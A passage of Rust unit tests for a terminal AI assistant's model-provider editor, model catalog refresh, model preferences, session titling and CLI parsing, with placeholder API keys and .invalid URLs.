        .error
        .as_deref()
        .is_some_and(|error| error.contains("Add another provider")));
    assert_eq!(std::fs::read_to_string(config_path).unwrap(), before);
}

#[test]
fn provider_editor_action_stores_a_direct_key_outside_config_and_selects_model() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(&config_path, "# keep direct-key comment\n").unwrap();
    let secrets = Arc::new(FakeProviderSecrets::default());
    let config_store = ConfigStore::with_secret_store(&config_path, secrets.clone());
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddProvider,
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    let editor = state.provider_editor.as_mut().unwrap();
    editor.draft.provider = "mimo".into();
    editor.draft.base_url = "https://example.invalid/v1".into();
    editor.draft.model = "mimo-v2.5-pro".into();
    editor.api_key = crate::provider_secrets::SecretValue::from_text("not-a-real-secret");
    let draft = editor.draft.clone();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(draft),
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(state.provider_editor.is_none());
    assert_eq!(state.current_model.as_ref().unwrap().id, "mimo-v2.5-pro");
    assert_eq!(config.providers["mimo"].api_key, "not-a-real-secret");
    assert_eq!(secrets.values.lock().unwrap()["mimo"], b"not-a-real-secret");
    let raw = std::fs::read_to_string(config_path).unwrap();
    assert!(raw.contains("# keep direct-key comment"));
    assert!(raw.contains("credential://ca/provider/mimo"));
    assert!(!raw.contains("not-a-real-secret"));
}

#[test]
fn add_model_action_prefills_selected_provider_and_safe_environment_reference() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.mimo]
base_url = "https://mimo.example.invalid/v1"
api_key = "${MIMO_API_KEY}"
models = ["mimo-v2.5"]

[defaults]
provider = "mimo"
model = "mimo-v2.5"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddModel(ModelInfo {
                id: "mimo-v2.5".into(),
                provider: "mimo".into(),
                display_name: "mimo-v2.5".into(),
            }),
        ),
        &session_store,
        &mut config,
        &config_store,
    );

    let editor = state.provider_editor.as_ref().unwrap();
    assert_eq!(editor.mode, crate::app::ProviderEditorMode::AddModel);
    assert_eq!(editor.draft.provider, "mimo");
    assert_eq!(editor.draft.base_url, "https://mimo.example.invalid/v1");
    assert_eq!(editor.draft.api_key_env, "MIMO_API_KEY");
    assert!(editor.draft.model.is_empty());
    assert_eq!(editor.field, crate::app::ProviderEditorField::Model);
    assert_eq!(editor.cursor, 0);

    let mut draft = editor.draft.clone();
    draft.model = "mimo-v2.5-pro".into();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(draft),
        &session_store,
        &mut config,
        &config_store,
    );

    assert_eq!(
        state.status_message.as_deref(),
        Some("Added mimo/mimo-v2.5-pro")
    );
    assert_eq!(state.current_model.as_ref().unwrap().id, "mimo-v2.5-pro");
    let raw = std::fs::read_to_string(config_path).unwrap();
    assert!(raw.contains("${MIMO_API_KEY}"));
    assert!(!raw.contains("resolved"));
}

#[test]
fn discovered_only_model_edit_adds_to_existing_provider() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.test]
base_url = "https://example.invalid/v1"
api_key = "${EDITOR_TEST_KEY}"
models = ["configured"]

[defaults]
provider = "test"
model = "configured"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let discovered = ModelInfo {
        id: "live-only".into(),
        provider: "test".into(),
        display_name: "live-only".into(),
    };

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::EditModel(discovered),
        ),
        &session_store,
        &mut config,
        &config_store,
    );

    let draft = state.provider_editor.as_ref().unwrap().draft.clone();
    assert_eq!(
        state.provider_editor.as_ref().unwrap().mode,
        crate::app::ProviderEditorMode::AddModel
    );
    assert_eq!(draft.original_model, None);
    assert_eq!(draft.provider, "test");
    assert_eq!(draft.model, "live-only");

    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(draft),
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(state.provider_editor.is_none());
    assert_eq!(state.current_model.as_ref().unwrap().id, "live-only");
    assert_eq!(
        state.status_message.as_deref(),
        Some("Added test/live-only")
    );
    let raw = std::fs::read_to_string(config_path).unwrap();
    assert!(raw.contains("${EDITOR_TEST_KEY}"));
    let persisted: CaConfig = toml::from_str(&raw).unwrap();
    assert_eq!(
        persisted.providers["test"].models,
        ["configured", "live-only"]
    );
}

#[test]
fn live_catalog_refresh_merges_rows_and_selection_persists_fallback() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.mimo]
base_url = "https://example.invalid/v1"
api_key = "${CATALOG_TEST_KEY}"
models = ["mimo-v2.5"]

[providers.offline]
base_url = "https://offline.invalid/v1"
api_key = ""
models = ["fallback"]

[defaults]
provider = "mimo"
model = "mimo-v2.5"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "mimo-v2.5".into(),
        provider: "mimo".into(),
        display_name: "mimo-v2.5".into(),
    });
    state.model_catalog_refreshing = true;

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::from([(
                "mimo".into(),
                vec!["mimo-v2.5-pro".into(), "mimo-v2.5-omni".into()],
            )]),
            documented: std::collections::HashMap::new(),
            failures: vec![("offline\u{1b}[31m".into(), "HTTP 503".into())],
        },
    );

    assert!(!state.model_catalog_refreshing);
    assert!(state.model_catalog_loaded);
    assert_eq!(state.model_list.len(), 4);
    assert_eq!(state.model_list[0].id, "mimo-v2.5");
    assert_eq!(state.model_list[1].id, "mimo-v2.5-omni");
    assert_eq!(state.model_list[2].id, "mimo-v2.5-pro");
    assert_eq!(state.model_list[3].id, "fallback");
    assert!(!state
        .model_catalog_status
        .as_deref()
        .unwrap()
        .contains('\u{1b}'));
    assert_eq!(
        state.model_catalog_provider_status["mimo"],
        "live · 2 models"
    );
    assert_eq!(
        state.model_catalog_provider_status["offline"],
        "configured fallback · HTTP 503"
    );

    let live_model = state.model_list[2].clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SelectModel(live_model),
        &session_store,
        &mut config,
        &config_store,
    );

    let raw = std::fs::read_to_string(config_path).unwrap();
    assert!(raw.contains("${CATALOG_TEST_KEY}"));
    let persisted: CaConfig = toml::from_str(&raw).unwrap();
    assert_eq!(persisted.defaults.model, "mimo-v2.5-pro");
    assert!(persisted.providers["mimo"]
        .models
        .contains(&"mimo-v2.5-pro".to_string()));
    assert!(config.providers["mimo"]
        .models
        .contains(&"mimo-v2.5-pro".to_string()));

    let selected = state.current_model.clone().unwrap();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::EditModel(selected),
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    assert_eq!(
        state.provider_editor.as_ref().unwrap().draft.original_model,
        Some("mimo-v2.5-pro".into())
    );
}

#[test]
fn model_selection_persists_recency_and_explicit_favorites_but_bare_is_memory_only() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.test]
base_url = "https://example.invalid/v1"
api_key = ""
models = ["one", "two"]

[defaults]
provider = "test"
model = "one"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.model_list = tui::input::build_model_list(&config.providers);
    state.model_preferences_store = model_preferences::ModelPreferencesStore::for_profile(
        temp.path(),
        &temp.path().join("profile"),
    )
    .unwrap();

    let selected = state.model_list[1].clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SelectModel(selected.clone()),
        &session_store,
        &mut config,
        &config_store,
    );
    assert_eq!(
        state.model_preferences_store.load().unwrap().recent[0]
            .identity
            .model,
        "two"
    );

    state.model_picker_open = true;
    state.selected_model_idx = 1;
    execute_input_action(
        &mut state,
        tui::commands::InputAction::ToggleModelFavorite(selected.clone()),
        &session_store,
        &mut config,
        &config_store,
    );
    assert!(state
        .model_preferences_store
        .load()
        .unwrap()
        .favorites
        .iter()
        .any(|identity| identity.matches(&selected)));
    assert_eq!(
        tui::input::visible_model_rows(&state)[state.selected_model_idx].model,
        selected
    );
    state.model_picker_open = false;

    let persistent_before = state.model_preferences_store.load().unwrap();
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    state.model_preferences_store = model_preferences::ModelPreferencesStore::unavailable();
    let bare_selected = state.model_list[0].clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SelectModel(bare_selected.clone()),
        &session_store,
        &mut config,
        &config_store,
    );
    assert!(state.model_preferences.recent[0]
        .identity
        .matches(&bare_selected));
    let persisted_store = model_preferences::ModelPreferencesStore::for_profile(
        temp.path(),
        &temp.path().join("profile"),
    )
    .unwrap();
    assert_eq!(persisted_store.load().unwrap(), persistent_before);
}

#[test]
fn provider_scoped_catalog_refresh_preserves_other_provider_cache_and_selection() {
    let config: CaConfig = toml::from_str(
        r#"[providers.mimo]
base_url = "https://mimo.invalid/v1"
api_key = "${MIMO_KEY}"
models = ["base"]

[providers.other]
base_url = "https://other.invalid/v1"
api_key = "${OTHER_KEY}"
models = ["other-base"]

[defaults]
provider = "mimo"
model = "base"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "base".into(),
        provider: "mimo".into(),
        display_name: "base".into(),
    });
    state.discovered_models = std::collections::HashMap::from([
        ("mimo".into(), vec!["old-live".into()]),
        ("other".into(), vec!["other-live".into()]),
    ]);
    state.model_catalog_provider_status = std::collections::HashMap::from([
        ("mimo".into(), "live · 1 model".into()),
        ("other".into(), "live · 1 model".into()),
    ]);
    state.model_list = tui::input::build_model_list_with_catalog(
        &config.providers,
        &state.discovered_models,
        Some("mimo"),
    );

    apply_provider_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::from([("mimo".into(), vec!["new-live".into()])]),
            documented: std::collections::HashMap::new(),
            failures: Vec::new(),
        },
        "mimo",
    );

    assert_eq!(state.discovered_models["mimo"], ["new-live"]);
    assert_eq!(state.discovered_models["other"], ["other-live"]);
    assert_eq!(
        state.model_catalog_provider_status["other"],
        "live · 1 model"
    );
    assert_eq!(state.current_model.as_ref().unwrap().id, "base");
    assert_eq!(
        state.model_catalog_status.as_deref(),
        Some("mimo: live · 1 model")
    );
}

#[test]
fn model_and_provider_counts_use_natural_singular_and_plural_copy() {
    assert_eq!(model_count(0), "0 models");
    assert_eq!(model_count(1), "1 model");
    assert_eq!(model_count(2), "2 models");
    assert_eq!(provider_count(1), "1 provider");
    assert_eq!(provider_count(2), "2 providers");
}

#[test]
fn failed_mimo_refresh_merges_documented_chat_models() {
    let config: CaConfig = toml::from_str(
        r#"[providers.mimo]
base_url = "https://token-plan-sgp.xiaomimimo.com/v1"
api_key = "${MIMO_API_KEY}"
models = ["mimo-v2.5"]

[defaults]
provider = "mimo"
model = "mimo-v2.5"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "mimo-v2.5".into(),
        provider: "mimo".into(),
        display_name: "mimo-v2.5".into(),
    });
    state.model_catalog_refreshing = true;

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::new(),
            documented: std::collections::HashMap::from([(
                "mimo".into(),
                vec!["mimo-v2.5".into(), "mimo-v2.5-pro".into()],
            )]),
            failures: vec![(
                "mimo".into(),
                "API key environment variable is not set".into(),
            )],
        },
    );

    assert_eq!(
        state
            .model_list
            .iter()
            .map(|model| model.id.as_str())
            .collect::<Vec<_>>(),
        ["mimo-v2.5", "mimo-v2.5-pro"]
    );
    assert_eq!(
        state.model_catalog_status.as_deref(),
        Some("2 models · 0 live · 1 fallback")
    );
    assert_eq!(
        state.model_catalog_provider_status["mimo"],
        "fallback · API key environment variable is not set"
    );
}

#[test]
fn failed_codex_catalog_keeps_all_supported_openai_models_visible() {
    let config: CaConfig = toml::from_str(
        r#"[providers.openai-codex]
base_url = "https://chatgpt.com/backend-api/codex"
api_key = ""
protocol = "openai_responses"
models = ["gpt-5.6-sol"]

[defaults]
provider = "openai-codex"
model = "gpt-5.6-sol"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let documented =
        model_catalog::documented_chat_models("openai-codex", &config.providers["openai-codex"]);

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::new(),
            documented: std::collections::HashMap::from([("openai-codex".into(), documented)]),
            failures: vec![(
                "openai-codex".into(),
                "catalog endpoint was unavailable".into(),
            )],
        },
    );

    assert_eq!(
        state.model_catalog_status.as_deref(),
        Some("4 models · 0 live · 1 fallback")
    );
    assert_eq!(
        state
            .model_list
            .iter()
            .map(|model| model.id.as_str())
            .collect::<Vec<_>>(),
        [
            "gpt-5.6-luna",
            "gpt-5.6-sol",
            "gpt-5.6-terra",
            "gpt-6.1-sol"
        ]
    );
    assert_eq!(
        state.model_catalog_provider_status["openai-codex"],
        "fallback · catalog endpoint was unavailable"
    );
}

fn native_codex_test_config() -> CaConfig {
    let mut config = CaConfig::default();
    let mut provider =
        provider_connect::FirstClassProvider::OpenAiCodex.candidate(String::new(), None);
    provider.models = vec!["configured-only".into()];
    config.providers = std::collections::HashMap::from([("openai-codex".into(), provider)]);
    config.defaults.provider = "openai-codex".into();
    config.defaults.model = "configured-only".into();
    config
}

fn native_codex_test_refresh(models: Option<Vec<String>>) -> model_catalog::CatalogRefresh {
    model_catalog::CatalogRefresh {
        catalogs: models
            .map(|models| std::collections::HashMap::from([("openai-codex".into(), models)]))
            .unwrap_or_default(),
        documented: std::collections::HashMap::from([(
            "openai-codex".into(),
            vec!["gpt-5.6-sol".into(), "not-live-fallback".into()],
        )]),
        failures: vec![],
    }
}

#[test]
fn native_codex_refresh_is_authoritative_and_retains_last_success_in_both_views() {
    for scoped in [false, true] {
        let config = native_codex_test_config();
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        let current = ModelInfo {
            id: "session-only".into(),
            display_name: "session-only".into(),
            provider: "openai-codex".into(),
        };
        state.current_model = Some(current.clone());
        let live = model_catalog::codex_fixture_models();
        let apply = |state: &mut AppState, refresh| {
            if scoped {
                apply_provider_catalog_refresh(state, &config, refresh, "openai-codex");
            } else {
                apply_model_catalog_refresh(state, &config, refresh);
            }
        };
        apply(&mut state, native_codex_test_refresh(Some(live.clone())));
        assert_eq!(state.discovered_models["openai-codex"], live);
        assert_eq!(state.model_list.len(), live.len() + 2);
        assert_eq!(
            state.model_catalog_provider_status["openai-codex"],
            "live · 7 models"
        );
        assert!(state.model_is_configured_only(&current));
        assert!(state
            .model_list
            .iter()
            .find(|model| model.id == "configured-only")
            .is_some_and(|model| state.model_is_configured_only(model)));
        assert!(!state
            .model_list
            .iter()
            .any(|model| model.id == "not-live-fallback"));
        assert_eq!(
            tui::input::selected_picker_model(&state),
            Some(current.clone())
        );

        let spark = state
            .model_list
            .iter()
            .find(|model| model.id == "gpt-5.3-codex-spark")
            .unwrap()
            .clone();
        state
            .model_preferences
            .record_selection(&current, chrono::Utc::now())
            .unwrap();
        state.model_picker_open = true;
        state.selected_model_idx = tui::input::visible_model_rows(&state)
            .iter()
            .position(|row| row.model == spark)
            .unwrap();
        for _ in 0..2 {
            let mut failed = native_codex_test_refresh(None);
            failed.failures = vec![("openai-codex".into(), "HTTP 503\u{1b}[31m".into())];
            apply(&mut state, failed);
            assert_eq!(state.discovered_models["openai-codex"], live);
            assert_eq!(state.codex_catalogs["openai-codex"], live);
            assert_eq!(
                state.model_catalog_provider_status["openai-codex"],
                "cached · HTTP 503"
            );
            assert_eq!(
                tui::input::selected_picker_model(&state),
                Some(spark.clone())
            );
            assert_eq!(state.current_model, Some(current.clone()));
            assert!(!state.model_is_configured_only(&spark));
        }
        apply(
            &mut state,
            native_codex_test_refresh(Some(vec!["gpt-5.4".into()])),
        );
        assert_eq!(state.discovered_models["openai-codex"], ["gpt-5.4"]);
        assert_eq!(
            state.model_catalog_provider_status["openai-codex"],
            "live · 1 model"
        );
        assert_eq!(state.model_list.len(), 3);
    }
}

#[test]
fn native_codex_empty_success_stays_empty_after_failure_in_both_views() {
    for scoped in [false, true] {
        let config = native_codex_test_config();
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        for models in [Some(Vec::new()), None] {
            let mut refresh = native_codex_test_refresh(models);
            if refresh.catalogs.is_empty() {
                refresh
                    .failures
                    .push(("openai-codex".into(), "request timed out".into()));
            }
            if scoped {
                apply_provider_catalog_refresh(&mut state, &config, refresh, "openai-codex");
            } else {
                apply_model_catalog_refresh(&mut state, &config, refresh);
            }
            assert!(state.codex_catalogs["openai-codex"].is_empty());
            assert!(state.discovered_models["openai-codex"].is_empty());
            assert_eq!(state.model_list.len(), 1);
            assert!(state.model_is_configured_only(&state.model_list[0]));
        }
        assert_eq!(
            state.model_catalog_provider_status["openai-codex"],
            "cached · request timed out"
        );
    }
}

#[test]
fn native_codex_catalog_model_beyond_gpt56_can_be_selected_without_profile_changes() {
    let temp = tempfile::tempdir().unwrap();
    let config_store = ConfigStore::new(temp.path().join("config.toml"));
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut config = native_codex_test_config();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    state.model_preferences_store = model_preferences::ModelPreferencesStore::unavailable();
    apply_model_catalog_refresh(
        &mut state,
        &config,
        native_codex_test_refresh(Some(model_catalog::codex_fixture_models())),
    );
    let model = state
        .model_list
        .iter()
        .find(|model| model.id == "gpt-5.3-codex-spark")
        .unwrap()
        .clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SelectModel(model.clone()),
        &session_store,
        &mut config,
        &config_store,
    );
    assert_eq!(state.current_model, Some(model));
    assert_eq!(
        config.providers["openai-codex"].models,
        ["configured-only", "gpt-5.3-codex-spark"]
    );
    assert!(config
        .effective_model_profile("openai-codex", "gpt-5.3-codex-spark")
        .is_none());
    assert!(!temp.path().join("config.toml").exists());
}

#[test]
fn mixed_catalog_refresh_counts_live_and_fallback_providers_once() {
    let config: CaConfig = toml::from_str(
        r#"[providers.deepseek]
base_url = "https://api.deepseek.com/v1"
api_key = ""
models = ["deepseek-v4-pro"]

[providers.mimo]
base_url = "https://token-plan-sgp.xiaomimimo.com/v1"
api_key = ""
models = ["mimo-v2.5-pro"]

[providers.openai]
base_url = "https://api.openai.com/v1"
api_key = "${OPENAI_API_KEY}"
models = ["gpt-5.6-sol"]

[providers.openai-codex]
base_url = "https://chatgpt.com/backend-api/codex"
api_key = ""
models = ["gpt-5.6-sol"]

[defaults]
provider = "openai-codex"
model = "gpt-5.6-sol"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::from([
                ("deepseek".into(), vec!["deepseek-v4-pro".into()]),
                ("mimo".into(), vec!["mimo-v2.5-pro".into()]),
            ]),
            documented: std::collections::HashMap::from([(
                "openai".into(),
                vec!["gpt-5.6-sol".into()],
            )]),
            failures: vec![
                ("openai".into(), "OPENAI_API_KEY is missing".into()),
                (
                    "openai-codex".into(),
                    "catalog endpoint was unavailable".into(),
                ),
            ],
        },
    );

    assert_eq!(
        state.model_catalog_status.as_deref(),
        Some("4 models · 2 live · 2 fallback")
    );
    assert_eq!(
        state.model_catalog_provider_status["openai"],
        "fallback · OPENAI_API_KEY is missing"
    );
    assert_eq!(
        state.model_catalog_provider_status["openai-codex"],
        "configured fallback · catalog endpoint was unavailable"
    );
}

#[test]
fn failed_provider_without_any_model_source_remains_unavailable() {
    let config: CaConfig = toml::from_str(
        r#"[providers.offline]
base_url = "https://offline.invalid/v1"
api_key = ""
models = []

[defaults]
provider = "offline"
model = ""
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::new(),
            documented: std::collections::HashMap::new(),
            failures: vec![("offline".into(), "could not connect".into())],
        },
    );

    assert_eq!(
        state.model_catalog_status.as_deref(),
        Some("1 model · 0 live · unavailable: offline")
    );
    assert_eq!(
        state.model_catalog_provider_status["offline"],
        "unavailable · could not connect"
    );
}

#[test]
fn provider_scoped_failed_codex_catalog_keeps_configured_fallback() {
    let config: CaConfig = toml::from_str(
        r#"[providers.openai-codex]
base_url = "https://chatgpt.com/backend-api/codex"
api_key = ""
models = ["gpt-5.6-sol"]

[defaults]
provider = "openai-codex"
model = "gpt-5.6-sol"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    apply_provider_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::new(),
            documented: std::collections::HashMap::new(),
            failures: vec![(
                "openai-codex".into(),
                "catalog endpoint was unavailable".into(),
            )],
        },
        "openai-codex",
    );

    assert_eq!(
        state.model_catalog_status.as_deref(),
        Some("openai-codex: configured fallback · catalog endpoint was unavailable")
    );
    assert_eq!(
        state.model_catalog_provider_status["openai-codex"],
        "configured fallback · catalog endpoint was unavailable"
    );
}

#[test]
fn failed_deepseek_refresh_uses_current_documented_models() {
    let config: CaConfig = toml::from_str(
        r#"[providers.deepseek]
base_url = "https://api.deepseek.com/v1"
api_key = "${DEEPSEEK_API_KEY}"
models = ["deepseek-v4-flash", "deepseek-v4-pro"]

[defaults]
provider = "deepseek"
model = "deepseek-v4-flash"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "deepseek-v4-flash".into(),
        provider: "deepseek".into(),
        display_name: "deepseek-v4-flash".into(),
    });

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::new(),
            documented: std::collections::HashMap::from([(
                "deepseek".into(),
                vec!["deepseek-v4-flash".into(), "deepseek-v4-pro".into()],
            )]),
            failures: vec![(
                "deepseek".into(),
                "API key environment variable is not set".into(),
            )],
        },
    );

    assert_eq!(
        state
            .model_list
            .iter()
            .map(|model| model.id.as_str())
            .collect::<Vec<_>>(),
        ["deepseek-v4-flash", "deepseek-v4-pro"]
    );
    assert!(!state
        .model_list
        .iter()
        .any(|model| model.id == "deepseek-chat"));
    assert_eq!(
        state.model_catalog_provider_status["deepseek"],
        "fallback · API key environment variable is not set"
    );
}

#[test]
fn catalog_refresh_keeps_selection_relative_to_active_filter() {
    let config: CaConfig = toml::from_str(
        r#"[providers.mimo]
base_url = "https://example.invalid/v1"
api_key = "${MIMO_API_KEY}"
models = ["mimo-v2.5"]

[defaults]
provider = "mimo"
model = "mimo-v2.5"
"#,
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.model_filter = "pro".into();
    state.current_model = Some(ModelInfo {
        id: "mimo-v2.5-pro".into(),
        provider: "mimo".into(),
        display_name: "mimo-v2.5-pro".into(),
    });

    apply_model_catalog_refresh(
        &mut state,
        &config,
        model_catalog::CatalogRefresh {
            catalogs: std::collections::HashMap::from([(
                "mimo".into(),
                vec!["mimo-v2.5-omni".into(), "mimo-v2.5-pro".into()],
            )]),
            documented: std::collections::HashMap::new(),
            failures: Vec::new(),
        },
    );

    assert_eq!(state.selected_model_idx, 0);
    let selected = state
        .model_list
        .iter()
        .filter(|model| tui::input::model_matches_filter(model, "pro"))
        .nth(state.selected_model_idx)
        .unwrap();
    assert_eq!(selected.id, "mimo-v2.5-pro");
}

#[test]
fn cli_parser_preserves_session_and_script_options() {
    let cli = parse_cli_args([
        "ca",
        "--session",
        "session-1",
        "--name",
        "demo",
        "--test",
        "tests/basic.ca",
    ])
    .expect("valid CLI arguments");

    assert_eq!(cli.resume_session.as_deref(), Some("session-1"));
    assert_eq!(cli.session_name.as_deref(), Some("demo"));
    assert_eq!(cli.test_script.as_deref(), Some("tests/basic.ca"));
}

#[test]
fn cli_short_session_flag_accepts_a_public_identifier() {
    let cli = parse_cli_args(["ca", "-s", "ses_0000000000000000000001"])
        .expect("public session ID should parse");
    assert_eq!(
        cli.resume_session.as_deref(),
        Some("ses_0000000000000000000001")
    );
}

#[test]
fn session_identity_is_allocated_and_named_before_the_first_turn() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "mimo".into(),
        id: "mimo-v2.5-pro".into(),
        display_name: "MiMo".into(),
    });
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "Check rsync on BSD via SSH".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });

    ensure_session_identity(&mut state);
    let session = state.current_session.as_ref().unwrap();
    assert_eq!(state.session_name, "Check rsync on BSD via SSH");
    assert_eq!(session.title, state.session_name);
    assert_eq!(state.job_owner.session_id, Some(session.id));
    assert!(state.session_title_pending);
    assert_eq!(state.session_title_generation, 1);

    let id = session.id;
    state.session_name = "Manual title".into();
    ensure_session_identity(&mut state);
    assert_eq!(state.current_session.as_ref().unwrap().id, id);
    assert_eq!(
        state.current_session.as_ref().unwrap().title,
        "Manual title"
    );
}

#[test]
fn generated_session_title_applies_only_to_the_matching_pending_session() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "Investigate a FreeBSD MOTD freeze".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    ensure_session_identity(&mut state);
    let session_id = state.current_session.as_ref().unwrap().id;

    apply_session_title_result(
        &mut state,
        &store,
        SessionTitleTaskResult {
            target: SessionTitleTarget::Current { session_id },
            generation: 1,
            outcome: Ok(SessionTitleSuccess::Current(
                "Fix FreeBSD MOTD freeze".into(),
            )),
        },
    );
    assert_eq!(state.session_name, "Fix FreeBSD MOTD freeze");
    assert!(!state.session_title_pending);

    state.session_title_generation = 2;
    apply_session_title_result(
        &mut state,
        &store,
        SessionTitleTaskResult {
            target: SessionTitleTarget::Current { session_id },
            generation: 1,
            outcome: Ok(SessionTitleSuccess::Current("Stale overwrite".into())),
        },
    );
    assert_eq!(state.session_name, "Fix FreeBSD MOTD freeze");
}

#[test]
fn cli_parser_preserves_repeatable_exact_skill_ids() {
    let cli = parse_cli_args([
        "ca",
        "--skill",
        "deploy",
        "--skill",
        "review-rust",
        "--prompt",
        "work",
    ])
    .unwrap();

    assert_eq!(cli.skills, ["deploy", "review-rust"]);
}

#[test]
fn cli_parser_accepts_list_models_flag() {
    let cli = parse_cli_args(["ca", "--list-models"]).expect("valid CLI arguments");
    assert!(cli.list_models);
}

#[test]
fn cli_parser_accepts_doctor_without_reinterpreting_positional_prompts() {
    let doctor = parse_cli_args(["ca", "--doctor", "--connect", "--output-format", "json"])
        .expect("valid doctor arguments");
    assert!(doctor.doctor);
    assert!(doctor.connect);
    assert_eq!(doctor.output_format, headless::OutputFormat::Json);

    let prompt = parse_cli_args(["ca", "doctor"]).expect("positional prompt remains valid");
    assert!(!prompt.doctor);
    assert_eq!(prompt.one_shot_prompt.as_deref(), Some("doctor"));

    let conflict =
        parse_cli_args(["ca", "--doctor", "diagnose"]).expect_err("doctor cannot consume a prompt");
    assert_eq!(conflict.kind(), clap::error::ErrorKind::ArgumentConflict);
    let jsonl = parse_cli_args(["ca", "--doctor", "--output-format", "jsonl"])
        .expect_err("doctor is an aggregate report");
    assert_eq!(jsonl.kind(), clap::error::ErrorKind::InvalidValue);

    let contracts = parse_cli_args([
        "ca",
        "--doctor",
        "--connect",
        "--provider-contract",
        "openai",
        "--provider-contract",
        "mimo",
    ])
    .expect("provider contracts are explicit and repeatable");
    assert_eq!(
        contracts.provider_contracts,
        [
            provider_contract_verifier::ProviderContractTarget::Openai,
            provider_contract_verifier::ProviderContractTarget::Mimo
        ]
    );
    assert!(parse_cli_args(["ca", "--doctor", "--provider-contract", "deepseek"]).is_err());
}

#[test]
